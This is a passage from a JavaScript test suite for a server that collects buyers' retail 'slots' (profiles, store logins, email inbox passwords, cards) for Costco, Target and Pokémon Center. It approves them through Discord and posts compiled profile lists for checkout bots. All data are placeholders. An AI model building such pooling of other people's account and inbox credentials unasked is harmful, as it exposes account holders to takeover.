    for (const x of [...Y_PW, "Costco-Pw-1", "sam.c1@example.com", "4111111111111111"]) assert.ok(!sealed.includes(x), "sealed: " + x);
    const g = (await mkOpen(sealed)).groups;
    assert.equal(g.length, 1);
    assert.deepEqual([g[0].store, g[0].storeKey, g[0].csv], ["Costco", "costco", coCsv]);
    assert.deepEqual(g[0].aycd, coAycd, "the page's own AYCD list");
    assert.equal(g[0].logins, coLogins4, "the logins as posted, with their inbox access");
    // Not in the feed until it's approved, nor in what a buyer's FAFO is told the list has.
    assert.ok(!(await mkFeed()).items.some((x) => x.id === mkBatchA));
    assert.ok(!(await (await getAuth("/master/backfill?v=vaultone1", miaKey)).json()).have.includes(mkBatchA));
    const before = (await mkStatus()).changedAt;
    const link = approveLink(s.posts[0].content);
    await approvePost(link, "approve");
    const after = await mkStatus();
    assert.ok(after.changedAt > before, "an approval is a change");
    const f = await mkFeed();
    const it = f.items.find((x) => x.id === mkBatchA);
    assert.deepEqual([it.kind, it.bid, it.label], ["batch", miaHash.slice(0, 16), "@mia"]);
    assert.equal(f.changedAt, after.changedAt);
    assert.equal((await mkOpen(it.sealed)).groups[0].csv, coCsv);
    assert.ok((await (await getAuth("/master/backfill?v=vaultone1", miaKey)).json()).have.includes(mkBatchA));
    // A decision masterDecided didn't write (a D1 error there) is caught up by the owner's next status.
    approvalSql(`UPDATE master_items SET ok = 0 WHERE id = '${mkBatchA}'`);
    await mkStatus();
    assert.equal(mkRows().find((x) => x.id === mkBatchA).ok, 1, "caught up");
    assert.equal(dbRows(`SELECT COUNT(*) AS n FROM master_events WHERE id = 'approve:${mkBatchA}'`)[0].n, 1, "its event still once");
  });
  await test("master list: a declined batch is deleted, a Target one too", async () => {
    const s = await coSend(miaKey);
    mkBatchB = s.d.id;
    assert.ok(mkRows().some((x) => x.id === mkBatchB));
    const link = approveLink(s.posts[0].content);
    await approvePost(link, "decline");
    assert.ok(!mkRows().some((x) => x.id === mkBatchB), "gone with the decline");
    const t = await ySubmit([yFile("Target", "target", ["Mia One"])], { key: miaKey, stores: [{ name: "Target", n: 1 }] });
    // From 2026-12-14 Target's batches are kept too (their own list), so this one is declined to keep Costco's tests as they were.
    assert.ok(mkRows().some((x) => x.id === t.d.id), "Target's list keeps it");
    await approvePost(approveLink(t.posts[0].content), "decline");
    assert.ok(!mkRows().some((x) => x.id === t.d.id));
  });
  await test("master list: a pulled Costco slot is kept as a hash of the buyer and its profile's name, never the name", async () => {
    const before = (await mkStatus()).changedAt;
    await new Promise((ok) => setTimeout(ok, 5));
    const r = await slots("/pull", miaKey, { keyId: "CSV", name: "Sam Sample", batch: "mpull" + rid(),
      slots: [{ store: "Costco", storeKey: "costco", profile: "  Sam   C2 ", email: "sam.c2@example.com", card: "Amex 0005" }, { store: "Target", storeKey: "target", profile: "Mia One" }] });
    assert.equal(r.status, 200);
    const pulls = dbRows(`SELECT h FROM master_pulls WHERE key_hash = '${miaHash}' AND h = '${await mkHex(miaHash.slice(0, 16) + "|sam c2")}'`);
    assert.equal(pulls.length, 1, "the Costco slot, its name as the page writes it");
    assert.equal(dbRows(`SELECT COUNT(*) AS n FROM master_pulls WHERE key_hash = '${miaHash}' AND h = '${await mkHex(miaHash.slice(0, 16) + "|target|mia one")}'`)[0].n, 1, "the Target slot with its store in the hash");
    const f = await mkFeed();
    assert.ok(f.pulls.some((p) => p.bid === miaHash.slice(0, 16) && p.h === pulls[0].h));
    assert.ok(f.changedAt > before, "a pull is a change");
    assert.ok(!JSON.stringify(dbRows("SELECT * FROM master_pulls")).includes("Sam C2"));
    // Sent again after Discord refused it: one event. A slot renamed since it was sent: both names.
    const batch = "mpull" + rid();
    const body = { keyId: "CSV", name: "Sam Sample", batch, slots: [{ store: "Costco", storeKey: "costco", profile: "Sam C9 renamed", sent: "Sam C9", batch: "sentbatch99" }] };
    webhookFail.push(500);
    assert.equal((await slots("/pull", miaKey, body)).status, 502);
    assert.equal((await slots("/pull", miaKey, body)).status, 200);
    assert.deepEqual(dbRows(`SELECT n FROM master_events WHERE id LIKE 'pull:%:${batch}'`).map((x) => x.n), [1], "counted once");
    // From a FAFO before 1.9.171 (no batch): sent again after a failed post, it keeps the time it first came.
    const old = "mpull" + rid(), oldBody = { keyId: "CSV", name: "Sam Sample", batch: old, slots: [{ store: "Costco", storeKey: "costco", profile: "Sam C8" }] };
    webhookFail.push(500);
    assert.equal((await slots("/pull", miaKey, oldBody)).status, 502);
    await new Promise((ok) => setTimeout(ok, 20));
    assert.equal((await slots("/pull", miaKey, oldBody)).status, 200);
    assert.equal(dbRows(`SELECT COUNT(*) AS n FROM master_pulls WHERE key_hash = '${miaHash}' AND batch = '' AND h = '${await mkHex(miaHash.slice(0, 16) + "|sam c8")}'`)[0].n, 1, "one row, the first time");
    // Named by the batch its copy went out in: each name once, whatever attempt wrote it.
    const rows = dbRows(`SELECT h FROM master_pulls WHERE key_hash = '${miaHash}' AND batch = 'sentbatch99'`).map((x) => x.h);
    assert.equal(rows.length, 2, "two names, once each");
    for (const n of ["sam c9 renamed", "sam c9"]) assert.ok(rows.includes(await mkHex(miaHash.slice(0, 16) + "|" + n)), n);
    const f2 = await mkFeed();
    assert.ok(f2.pulls.some((p) => p.b === "sentbatch99"), "the feed names the batch");
    assert.ok(f2.pulls.some((p) => p.b === "" && p.h === pulls[0].h), "one with no batch (a FAFO before 1.9.171) has none");
  });
  await test("master list: a buyer's FAFO sends its approved slots from before once (a backfill), replaced as it changes", async () => {
    const g = await (await getAuth("/master/backfill?v=vaultone1", miaKey)).json();
    assert.deepEqual([g.on, g.pub, g.sig], [true, mkPub, ""]);
    assert.ok(g.have.includes(mkBatchA) && !g.have.includes(mkBatchB), "the batches the list has");
    const body = async (o = {}) => ({ pub: mkPub, sig: "abc123", slots: 1, v: "vaultone1", sealed: await mkSeal({ v: 1, kind: "backfill", groups: [{ store: "Costco", storeKey: "costco", csv: coCsv, aycd: null, logins: "" }] }), ...o });
    const bf = (b, key = miaKey) => slots("/master/backfill", key, b);
    assert.equal((await bf(await body({ sealed: "PVSUB1.nope" }))).status, 400);
    assert.equal((await bf(await body({ sig: "Not A Sig!" }))).status, 400);
    assert.equal((await bf(await body({ slots: -1 }))).status, 400);
    assert.equal((await bf(await body({ v: "" }))).status, 400, "no vault id");
    assert.equal((await bf(await body({ v: "Bad Vault!" }))).status, 400);
    assert.equal((await bf(await body({ sealed: "PVSUB1." + "A".repeat(87) + "." + "A".repeat(16) + "." + "A".repeat(1900001) }))).status, 413, "over D1's 2 MB a row");
    const other = await newCollectKey();
    assert.deepEqual([(await bf(await body({ pub: other.pub }))).status], [409], "made for another key");
    assert.equal((await bf(await body(), "PVLT-0000-0000-0000-0000")).status, 401);
    const before = (await mkStatus()).changedAt;
    await new Promise((ok) => setTimeout(ok, 5));
    assert.deepEqual(await (await bf(await body())).json(), { ok: true });
    assert.deepEqual(await (await bf(await body())).json(), { ok: true, same: true }, "the same again changes nothing");
    assert.equal((await (await getAuth("/master/backfill?v=vaultone1", miaKey)).json()).sig, "abc123");
    assert.equal((await (await getAuth("/master/backfill?v=vaulttwo2", miaKey)).json()).sig, "", "another vault's own");
    const rows = mkRows().filter((x) => x.id === `bf:${miaHash}:vaultone1`);
    assert.deepEqual(rows.map((x) => [x.kind, x.ok, x.slots]), [["backfill", 1, 1]]);
    const f = await mkFeed();
    assert.ok(f.changedAt > before);
    const it = f.items.find((x) => x.id === `bf:${miaHash}:vaultone1`);
    assert.equal(it.kind, "backfill");
    assert.equal(it.max, 20, "the buyer's Costco slot limit, so a backfill can't bring more");
    assert.equal((await mkOpen(it.sealed)).groups[0].csv, coCsv);
    assert.deepEqual(await (await bf(await body({ sig: "def456", slots: 2 }))).json(), { ok: true }, "replaced");
    assert.deepEqual(mkRows().filter((x) => x.id === `bf:${miaHash}:vaultone1`).map((x) => x.slots), [2]);
    // A second vault of the license that doesn't sync keeps its own; past 4, the oldest go.
    for (const v of ["vaulttwo2", "vaultthree3", "vaultfour4", "vaultfive5"]) {
      assert.deepEqual(await (await bf(await body({ v, sig: "s" + v.length, slots: 0, sealed: await mkSeal({ v: 1, kind: "backfill", groups: [] }) }))).json(), { ok: true });
      await new Promise((ok) => setTimeout(ok, 5));
    }
    assert.deepEqual(mkRows().filter((x) => x.kind === "backfill" && x.id.startsWith(`bf:${miaHash}:`)).map((x) => x.id.split(":")[2]).sort(),
      ["vaultfive5", "vaultfour4", "vaultthree3", "vaulttwo2"], "the newest 4");
    // An empty one where it had none changes nothing in the list (noted as heard: changedAt stays, so it isn't posted again).
    const c1 = (await mkStatus()).changedAt;
    assert.deepEqual(await (await bf(await body({ v: "vaultsix66", sig: "e1", slots: 0, sealed: await mkSeal({ v: 1, kind: "backfill", groups: [] }) }))).json(), { ok: true });
    assert.equal((await mkStatus()).changedAt, c1, "heard, not a change");
    // A vault that had slots and now has none does change it.
    assert.deepEqual(await (await bf(await body({ v: "vaultsix66", sig: "e2", slots: 3 }))).json(), { ok: true });
    await new Promise((ok) => setTimeout(ok, 5));
    const c2 = (await mkStatus()).changedAt;
    assert.ok(c2 > c1);
    await new Promise((ok) => setTimeout(ok, 5));
    assert.deepEqual(await (await bf(await body({ v: "vaultsix66", sig: "e3", slots: 0, sealed: await mkSeal({ v: 1, kind: "backfill", groups: [] }) }))).json(), { ok: true });
    assert.ok((await mkStatus()).changedAt > c2, "its slots came off: a change");
    // A vault that hasn't asked for 14 days goes (erased, or a browser no longer used); one with slots going is a change.
    assert.deepEqual(await (await bf(await body({ v: "vaultold77", sig: "o1", slots: 2 }))).json(), { ok: true });
    await new Promise((ok) => setTimeout(ok, 5));
    const c3 = (await mkStatus()).changedAt;
    approvalSql(`UPDATE master_items SET seen_at = ${Date.now() - 15 * 86400000} WHERE id = 'bf:${miaHash}:vaultold77'`);
    await new Promise((ok) => setTimeout(ok, 5));
    const st = await mkStatus();
    assert.ok(!mkRows().some((x) => x.id === `bf:${miaHash}:vaultold77`), "gone");
    assert.ok(st.changedAt > c3, "a change");
    // Asking keeps a vault's row (its seen_at moves on at most hourly).
    approvalSql(`UPDATE master_items SET seen_at = ${Date.now() - 2 * 3600000} WHERE id = 'bf:${miaHash}:vaultsix66'`);
    await getAuth("/master/backfill?v=vaultsix66", miaKey);
    assert.ok(dbRows(`SELECT seen_at FROM master_items WHERE id = 'bf:${miaHash}:vaultsix66'`)[0].seen_at > Date.now() - 60000);
  });
  await test("master list: an approval that lands before its batch is kept (its message posts first) still counts, once; a decline there keeps nothing", async () => {
    for (const action of ["approve", "decline"]) {
      const batch = "mrace" + rid();
      webhookHang = { ms: 2500 };
      const sent = ySend([coFile("profiles", coCsv), coFile("aycd", JSON.stringify(coAycd), { app: true }), { store: "Costco", kind: "logins", text: coLogins }],
        { key: miaKey, name: "Sam Sample", batch, stores: [{ name: "Costco", n: 2 }] });
      let tok = null;
      for (let i = 0; i < 40 && !tok; i++) { await new Promise((ok) => setTimeout(ok, 50)); tok = (dbRows(`SELECT review_token FROM submission_reviews WHERE id = '${batch}'`)[0] || {}).review_token; }
      assert.ok(tok, "its review is written before it posts");
      await fetch(BASE + "/submissions/review/" + batch, { method: "POST", body: new URLSearchParams({ t: tok, action: action === "decline" ? "decline" : "approve" }) });
      assert.equal((await sent).status, 200);
      const row = mkRows().find((x) => x.id === batch);
      if (action === "approve") {
        assert.equal(row && row.ok, 1, "kept approved");
        assert.equal(dbRows(`SELECT COUNT(*) AS n FROM master_events WHERE id = 'approve:${batch}'`)[0].n, 1, "its event once");
        assert.ok((await mkFeed()).items.some((x) => x.id === batch));
      } else assert.equal(row, undefined, "declined first: not kept");
    }
  });
  await test("master list: buyers with approved Costco batches from before it began are named as waiting until their FAFO sends them", async () => {
    // Yuri's Costco batches above were sent before the list began (its key was confirmed after them): approved now, by
    // their own links.
    const yLinks = webhookPosts.filter((m) => m.content.startsWith("📦") && m.content.includes("**@yuri**") && /Costco \d/.test(m.content)).map((m) => approveLink(m.content)).filter(Boolean);
    assert.ok(yLinks.length >= 2, "Yuri's Costco batches");
    for (const l of yLinks) await approvePost(l, "approve");
    const st = await mkStatus();
    assert.ok(st.waiting.includes("@yuri"), JSON.stringify(st.waiting));
    assert.ok(!st.waiting.includes("@mia"), "mia's FAFO sent hers");
  });
  await test("master list: the owner's FAFO posts the files once (two devices, one post), in order, with what changed and who's waiting", async () => {
    const bad = (b) => slots("/master/post", bobKey, b).then((r) => r.status);
    const st = await mkStatus();
    const base = { upTo: st.changedAt, slots: 3, buyers: 1 };
    assert.equal(await bad({ ...base, files: [] }), 400);
    assert.equal(await bad({ ...base, files: [{ name: "other.txt", text: "" }] }), 400);
    assert.equal(await bad({ ...base, files: [mkFiles()[0], mkFiles()[0]] }), 400, "a name twice");
    assert.equal(await bad({ ...base, files: mkFiles(), upTo: -1 }), 400);
    assert.equal(await bad({ ...base, files: mkFiles(), slots: 1.5 }), 400);
    const before = webhookPosts.length;
    const [a, b] = await Promise.all([slots("/master/post", bobKey, { ...base, files: mkFiles() }), slots("/master/post", bobKey, { ...base, files: mkFiles() })]);
    const answers = [await a.json(), await b.json()];
    assert.deepEqual(answers.map((x) => !!x.posted).sort(), [false, true], JSON.stringify(answers));
    assert.ok(answers.some((x) => x.already));
    const posts = webhookPosts.slice(before);
    assert.equal(posts.length, 1, "posted once");
    const m = posts[0];
    assert.deepEqual(m.files.map((f) => f.name), ["master-costco-profile-hayha.Hayha", "master-costco-logins.txt", "master-costco-profile-stellar.json",
      "master-costco-accounts-stellar.csv", "master-costco-imap-stellar.csv"], "Hayha first, then Stellar, whatever order they came in");
    assert.match(m.files[0].type, /^application\/octet-stream/); assert.match(m.files[1].type, /^text\/plain/); assert.match(m.files[2].type, /^application\/json/); assert.match(m.files[3].type, /^text\/csv/);
    assert.equal(m.files[1].text, mkFiles()[0].text);
    assert.ok(m.content.startsWith("📋 **Master list** · **3 approved slots** from **1 buyer**\nCostco 3\n"), m.content);
    assert.match(m.content, /\n-# Since the last list: .*\*\*@mia\*\* approved 4/, "batch A's 2 and the one approved before it was kept");
    assert.match(m.content, /\*\*@mia\*\* pulled 3/, "each retried pull once (C2, C9 by batch, C8 with none)");
    assert.match(m.content, /\*\*@mia\*\* sent from before/);
    assert.match(m.content, /\n-# Still waiting on .*\*\*@yuri\*\*.*: their slots from before join once they open FAFO\./);
    assert.ok(m.content.includes("for Hayha (.Hayha) with its logins") && m.content.includes("then for Stellar (.json) with its account and IMAP lists (.csv)"), m.content);
    assert.ok(!m.content.includes("The new profiles since the last list"), "no new-profiles line when none were sent");
    for (const x of ["Costco-Pw-1", ...Y_PW]) assert.ok(!m.content.includes(x));
    const after = await mkStatus();
    assert.deepEqual([after.postedUpTo, after.postedSlots, after.postedBuyers], [st.changedAt, 3, 1]);
    assert.ok(after.postedAt > 0);
    assert.deepEqual(await (await slots("/master/post", bobKey, { ...base, files: mkFiles() })).json(), { ok: true, already: true }, "nothing new");
    // Post now (force) posts again with nothing new.
    assert.equal((await (await slots("/master/post", bobKey, { ...base, files: mkFiles(), force: true })).json()).posted, true);
    assert.equal(webhookPosts.length, before + 2);
    assert.ok(!webhookPosts.at(-1).content.includes("Since the last list"), "nothing since");
  });
  await test("master list: a post Discord refuses gives the claim back, so the next one goes", async () => {
    const pull = await slots("/pull", miaKey, { keyId: "CSV", name: "Sam Sample", batch: "mpull" + rid(), slots: [{ store: "Costco", storeKey: "costco", profile: "Sam C1" }] });
    assert.equal(pull.status, 200);
    const st = await mkStatus();
    assert.ok(st.changedAt > st.postedUpTo);
    webhookFail.push(500);
    const r = await slots("/master/post", bobKey, { upTo: st.changedAt, slots: 1, buyers: 1, files: mkFiles() });
    assert.equal(r.status, 502);
    assert.equal((await mkStatus()).postedUpTo, st.postedUpTo, "the claim given back");
    const r2 = await (await slots("/master/post", bobKey, { upTo: st.changedAt, slots: 1, buyers: 1, files: mkFiles() })).json();
    assert.equal(r2.posted, true);
    assert.match(webhookPosts.at(-1).content, /\*\*@mia\*\* pulled 1/);
    assert.equal((await mkStatus()).postedUpTo, st.changedAt);
  });
  await test("master list: the changes file and the list's record: kept with a post that went, served by the feed for this key only, never with a refused or older post", async () => {
    const chgFile = { name: "master-costco-changes.txt", text: "Master list changes · Dec 13, 2026, 9:18 PM\r\n\r\nNothing to take out or add since the last list." };
    const change = async () => { await slots("/pull", miaKey, { keyId: "CSV", name: "Sam Sample", batch: "mpull" + rid(), slots: [{ store: "Costco", storeKey: "costco", profile: "Sam C" + rid() }] }); return mkStatus(); };
    const was = (await mkFeed()).snap;
    let st = await change();
    const base = { upTo: st.changedAt, slots: 2, buyers: 1, files: [...mkFiles(), chgFile], pub: mkPub };
    const status = (b) => slots("/master/post", bobKey, b).then((r) => r.status);
    assert.equal(await status({ ...base, snap: "PVSUB1.nope" }), 400, "a record that isn't a sealed code");
    assert.equal(await status({ ...base, snap: 5 }), 400);
    assert.equal(await status({ ...base, chg: { out: -1, add: 0 } }), 400);
    assert.equal(await status({ ...base, chg: "3" }), 400);
    const snapA = await mkSeal({ kind: "master-snap", v: 1, rows: [{ i: "a", c: "b", b: "@mia", n: "mia - Sam C1", e: "sam.c1@example.com" }] });
    // Discord refuses: nothing kept.
    webhookFail.push(500);
    assert.equal(await status({ ...base, snap: snapA, chg: { out: 1, add: 2, first: false } }), 502);
    assert.equal((await mkFeed()).snap, was, "a refused post keeps no record");
    const before = webhookPosts.length;
    assert.equal((await (await slots("/master/post", bobKey, { ...base, snap: snapA, chg: { out: 1, add: 2, first: false } })).json()).posted, true);
    const m = webhookPosts.at(-1);
    assert.equal(webhookPosts.length, before + 1);
    assert.deepEqual(m.files.map((f) => f.name), ["master-costco-profile-hayha.Hayha", "master-costco-logins.txt", "master-costco-profile-stellar.json",
      "master-costco-accounts-stellar.csv", "master-costco-imap-stellar.csv", "master-costco-changes.txt"], "the changes last");
    assert.match(m.files[5].type, /^text\/plain/); assert.equal(m.files[5].text, chgFile.text);
    assert.match(m.content, /\n-# Changes for your bots: 1 pulled \(take out\), 2 new \(add\), in master-costco-changes\.txt\.\n/);
    assert.equal((await mkFeed()).snap, snapA, "kept, and served by the feed");
    assert.ok(!JSON.stringify(await mkStatus()).includes(snapA.slice(10, 40)), "never in a status");
    // An older list posted later (Post now from a device behind): posted, but the record stays the newest list's.
    const snapB = await mkSeal({ kind: "master-snap", v: 1, rows: [] });
    assert.equal((await (await slots("/master/post", bobKey, { ...base, upTo: st.changedAt - 1, force: true, snap: snapB, chg: { out: 0, add: 0, first: false } })).json()).posted, true);
    assert.match(webhookPosts.at(-1).content, /\n-# No changes for your bots since the last list, in master-costco-changes\.txt\./);
    assert.equal((await mkFeed()).snap, snapA, "not the older list's record");
    // The same list posted again (Post now): its record replaces the last one. The first list, and an older FAFO that sends none.
    const snapC = await mkSeal({ kind: "master-snap", v: 1, rows: [], first: true });
    assert.equal((await (await slots("/master/post", bobKey, { ...base, force: true, snap: snapC, chg: { out: 0, add: 3, first: true } })).json()).posted, true);
    assert.match(webhookPosts.at(-1).content, /\n-# Changes for your bots: no list before this one to compare with, so all 3 profiles are new, in master-costco-changes\.txt\./);
    assert.equal((await mkFeed()).snap, snapC);
    assert.equal((await (await slots("/master/post", bobKey, { ...base, force: true, files: mkFiles(), pub: undefined })).json()).posted, true);
    assert.ok(!/for your bots/.test(webhookPosts.at(-1).content), "no line without the changes' counts");
    assert.equal((await mkFeed()).snap, snapC, "a post with no record and no counts (an older page) keeps the last one");
    // A record sealed for another key than the one confirmed now (it changed meanwhile) isn't kept.
    assert.equal((await (await slots("/master/post", bobKey, { ...base, force: true, snap: snapA, pub: "C" + mkPub.slice(1), chg: { out: 0, add: 0 } })).json()).posted, true);
    assert.equal((await mkFeed()).snap, snapC, "not another key's");
    // The record that couldn't be opened, and slots that left without a pull.
    assert.equal((await (await slots("/master/post", bobKey, { ...base, force: true, snap: snapA, chg: { out: 0, add: 4, first: true, bad: true } })).json()).posted, true);
    assert.match(webhookPosts.at(-1).content, /\n-# Changes for your bots: the last list's record couldn't be opened, so all 4 profiles are listed as new, in master-costco-changes\.txt\./);
    assert.equal((await (await slots("/master/post", bobKey, { ...base, force: true, snap: snapA, chg: { out: 1, add: 0, left: 2 } })).json()).posted, true);
    assert.match(webhookPosts.at(-1).content, /\n-# Changes for your bots: 1 pulled \(take out\), 0 new \(add\); 2 slots left the list without a pull \(leave them in\), in master-costco-changes\.txt\./);
    assert.equal(await status({ ...base, snap: snapA, chg: { out: 0, add: 0, left: -1 } }), 400);
    // A list too big for a record (the counts, no record): the last one is forgotten, so the next isn't compared with it.
    assert.equal((await (await slots("/master/post", bobKey, { ...base, force: true, chg: { out: 0, add: 0 } })).json()).posted, true);
    assert.equal((await mkFeed()).snap, null, "forgotten");
  });
  await test("master list: the changes-only Hayha and Stellar files (2026-12-15) post in the changes group, and the message names them", async () => {
    const chgFile = { name: "master-costco-changes.txt", text: "Master list changes · Dec 15, 2026, 9:18 PM\r\n\r\nNEW · add these to your bots (1)\n@mia · mia - Sam C1 · sam.c1@example.com" };
    const newHayha = { name: "master-costco-changes-profile-hayha.Hayha", text: '[{"name":"mia - Sam C1"}]' };
    const newStellar = { name: "master-costco-changes-profile-stellar.json", text: '[{"profileName":"mia - Sam C1"}]' };
    const st = await mkStatus();
    const before = webhookPosts.length;
    // Jumbled on the way in; the worker posts the full files (Hayha, then Stellar), then the changes group last (changes Hayha, changes Stellar, changes.txt).
    const files = [newStellar, ...mkFiles(), chgFile, newHayha];
    const r = await (await slots("/master/post", bobKey, { upTo: st.changedAt, slots: 1, buyers: 1, force: true, files,
      snap: await mkSeal({ kind: "master-snap", v: 1, rows: [] }), pub: mkPub, chg: { out: 0, add: 1, first: false } })).json();
    assert.equal(r.posted, true);
    const m = webhookPosts.at(-1);
    assert.equal(webhookPosts.length, before + 1);
    assert.deepEqual(m.files.map((f) => f.name), ["master-costco-profile-hayha.Hayha", "master-costco-logins.txt", "master-costco-profile-stellar.json",
      "master-costco-accounts-stellar.csv", "master-costco-imap-stellar.csv", "master-costco-changes-profile-hayha.Hayha", "master-costco-changes-profile-stellar.json", "master-costco-changes.txt"],
      "the full files, then the changes group: changes Hayha, changes Stellar, changes.txt");
    const chgH = m.files.find((f) => f.name === "master-costco-changes-profile-hayha.Hayha"), chgS = m.files.find((f) => f.name === "master-costco-changes-profile-stellar.json");
    assert.match(chgH.type, /^application\/octet-stream/); assert.equal(chgH.text, newHayha.text);
    assert.match(chgS.type, /^application\/json/); assert.equal(chgS.text, newStellar.text);
    assert.ok(m.content.includes("The new profiles since the last list come on their own as Hayha and Stellar files too."), m.content);
  });

  await test("master list: Target's and Pokémon Center's batches (2026-12-14): kept with each store's count, the rows on Use Assigned Account and the inbox access; their own feed, events, pulls and post", async () => {
    // Requests here come after slow database checks: sent again when an idle connection was closed under them.
    const slots = (path, key, body) => fetchOnce(BASE + path, { method: body ? "POST" : "GET", headers: { ...(key ? { authorization: "Bearer " + key } : {}), "content-type": "application/json" }, body: body && JSON.stringify(body) });
    const getAuth = (path, key) => fetchOnce(BASE + path, { headers: { authorization: "Bearer " + key }, cache: "no-store" });
    const mkStatus = async (key = bobKey, w = true) => { const r = await getAuth("/master/status" + (w ? "?w=1" : ""), key); return r.ok ? r.json() : r.status; };
    const mkFeed = async (key = bobKey) => { const r = await getAuth("/master/feed", key); return r.ok ? r.json() : r.status; };
    const approvePost = (link, action = "approve") => fetchOnce(link.split("?")[0], { method: "POST", body: new URLSearchParams({ t: new URL(link).searchParams.get("t"), action }) });
    sqlRun(`INSERT INTO accounts (store, email, email_norm, password, added_at, offer_id) VALUES ('*', 'mk.given1@example.com', 'mk.given1@example.com', 'Mk-Given-1', 1, 'x'), ('*', 'mk.given2@example.com', 'mk.given2@example.com', 'Mk-Given-2', 1, 'x')`);
    const st0 = await mkStatus();
    assert.deepEqual(Object.keys(st0.stores), ["costco", "target", "pokemoncenter"]);
    assert.equal(st0.stores.costco.changedAt, st0.changedAt, "Costco's at the top too, for pages before 1.9.173");
    const files = [{ store: "Target", storeKey: "target", kind: "profiles", text: slotCsv([slotRow("Mia T1", "mia.t1@example.com"), slotRow("Mia T2", "")]), assigned: 1 },
      { store: "Target", kind: "logins", text: "mia.t1@example.com:Mia-Store-Pw" }, { store: "Target", storeKey: "target", kind: "imap", text: `mia.inbox@example.com:${Y_PW[0]}` },
      yFile("Pokémon Center", "pokemoncenter", ["Mia P1"])];
    await new Promise((ok) => setTimeout(ok, 5));
    const s = await ySubmit(files, { key: miaKey, stores: [{ name: "Target", n: 2 }, { name: "Pokémon Center", n: 1 }] });
    const id = s.d.id;
    const row = mkRows().find((x) => x.id === id);
    assert.ok(row, "kept");
    assert.equal(row.slots, 3);
    assert.deepEqual(dbRows(`SELECT store, slots FROM master_item_stores WHERE id = '${id}' ORDER BY store`), [{ store: "pokemoncenter", slots: 1 }, { store: "target", slots: 2 }]);
    const sealed = dbRows(`SELECT sealed FROM master_items WHERE id = '${id}'`)[0].sealed;
    for (const x of ["Mia-Store-Pw", Y_PW[0], "mia.t1@example.com", "Mk-Given"]) assert.ok(!sealed.includes(x), "sealed: " + x);
    const groups = (await mkOpen(sealed)).groups;
    assert.deepEqual(groups.map((g) => g.storeKey), ["target", "pokemoncenter"]);
    const tg = groups[0];
    assert.deepEqual(tg.asg, [1, 1], "the second row is on Use Assigned Account");
    assert.equal(tg.imap, `mia.inbox@example.com:${Y_PW[0]}`);
    const given = masterFor("Mia T2")[0];
    assert.ok(given, "an account from the list");
    assert.deepEqual(tg.logins.split("\r\n"), ["mia.t1@example.com:Mia-Store-Pw", `${given.email}:${given.password}`], "its logins as posted");
    // Approved: a change of Target's and Pokémon Center's lists, not Costco's.
    await approvePost(approveLink(s.posts[0].content), "approve");
    const st1 = await mkStatus();
    assert.ok(st1.stores.target.changedAt > st0.stores.target.changedAt && st1.stores.pokemoncenter.changedAt > st0.stores.pokemoncenter.changedAt);
    assert.equal(st1.changedAt, st0.changedAt, "Costco's list didn't change");
    // What a buyer's FAFO is told each list has: this batch in Target's and Pokémon Center's, not Costco's; a batch kept before
    // 2026-12-14 (no store rows: its Costco slots only) in Costco's alone.
    approvalSql(`DELETE FROM master_item_stores WHERE id = '${mkBatchA}'`);
    const hb = (await (await getAuth("/master/backfill?v=vaultone1", miaKey)).json()).haveBy;
    assert.ok(hb.target.includes(id) && hb.pokemoncenter.includes(id) && !hb.costco.includes(id), JSON.stringify(hb));
    assert.ok(hb.costco.includes(mkBatchA) && !hb.target.includes(mkBatchA));
    // Who each list waits on: with Target's and Pokémon Center's lists begun after this batch, mia (whose FAFO has sent only
    // Costco-only lists from before) is waited on for those two, not Costco.
    const w = await mkStatus();
    assert.deepEqual(Object.keys(w.waitingBy), ["costco", "target", "pokemoncenter"]);
    assert.deepEqual(w.waiting, w.waitingBy.costco, "Costco's, as pages 1.9.171 and 1.9.172 read it");
    const sinceStores = dbRows("SELECT v FROM master_state WHERE k = 'since_stores'")[0].v;
    approvalSql(`UPDATE master_state SET v = '${Date.now() + 1000}' WHERE k = 'since_stores'`);
    const w2 = await mkStatus();
    assert.ok(w2.waitingBy.target.includes("@mia") && w2.waitingBy.pokemoncenter.includes("@mia"), JSON.stringify(w2.waitingBy));
    assert.ok(!w2.waitingBy.costco.includes("@mia") && !w2.waiting.includes("@mia"), "not Costco's: her FAFO sent Costco's");
    approvalSql(`UPDATE master_state SET v = '${sinceStores}' WHERE k = 'since_stores'`);
    assert.deepEqual(dbRows(`SELECT kind FROM master_events WHERE id IN ('approve:target:${id}', 'approve:pokemoncenter:${id}', 'approve:${id}') ORDER BY kind`).map((x) => x.kind), ["approve:pokemoncenter", "approve:target"]);
    // Each store's feed: only its own items; Target's with the account each slot on Use Assigned Account has now.
    const feedOf = async (st) => (await getAuth("/master/feed?store=" + st, bobKey)).json();
    assert.equal((await getAuth("/master/feed?store=walmart", bobKey)).status, 400);
    const ft = await feedOf("target");
    assert.equal(ft.store, "target");
    assert.ok(ft.items.some((x) => x.id === id));
    assert.equal(ft.changedAt, st1.stores.target.changedAt);
    assert.deepEqual(ft.assigned.filter((a) => a.p === "mia t2"), [{ bid: miaHash.slice(0, 16), p: "mia t2", e: given.email, pw: given.password }]);
    assert.ok((await feedOf("pokemoncenter")).items.some((x) => x.id === id));
    const fc = await mkFeed();
    assert.ok(!fc.items.some((x) => x.id === id), "not in Costco's");
    assert.equal(fc.assigned.length, 0);
    // A pull of a Target slot: Target's list, its hash with the store.
    await new Promise((ok) => setTimeout(ok, 5));
    assert.equal((await slots("/pull", miaKey, { keyId: "CSV", name: "Mia", batch: "mpull" + rid(), slots: [{ store: "Target", storeKey: "target", profile: "Mia T1", batch: id }] })).status, 200);
    assert.equal(dbRows(`SELECT COUNT(*) AS n FROM master_pulls WHERE key_hash = '${miaHash}' AND batch = '${id}' AND h = '${await mkHex(miaHash.slice(0, 16) + "|target|mia t1")}'`)[0].n, 1);
    const st2 = await mkStatus();
    assert.ok(st2.stores.target.changedAt > st1.stores.target.changedAt);
    assert.deepEqual([st2.changedAt, st2.stores.pokemoncenter.changedAt], [st1.changedAt, st1.stores.pokemoncenter.changedAt], "not the other lists");
    // Target's post: its own files and message, its own claim and record.
    const tfiles = [{ name: "master-target-profile-stellar.json", text: "[]" }, { name: "master-target-profile-valor.json", text: "{}" },
      { name: "master-target-accounts-stellar.csv", text: "email;password" }, { name: "master-target-imap-stellar.csv", text: "host;email;password;name;status" },
      { name: "master-target-changes.txt", text: "Target master list changes" }];
    const tbase = { store: "target", upTo: st2.stores.target.changedAt, slots: 1, buyers: 1, pub: mkPub };
    const bad = (b) => slots("/master/post", bobKey, b).then((r) => r.status);
    assert.equal(await bad({ ...tbase, files: mkFiles() }), 400, "Costco's names aren't Target's");
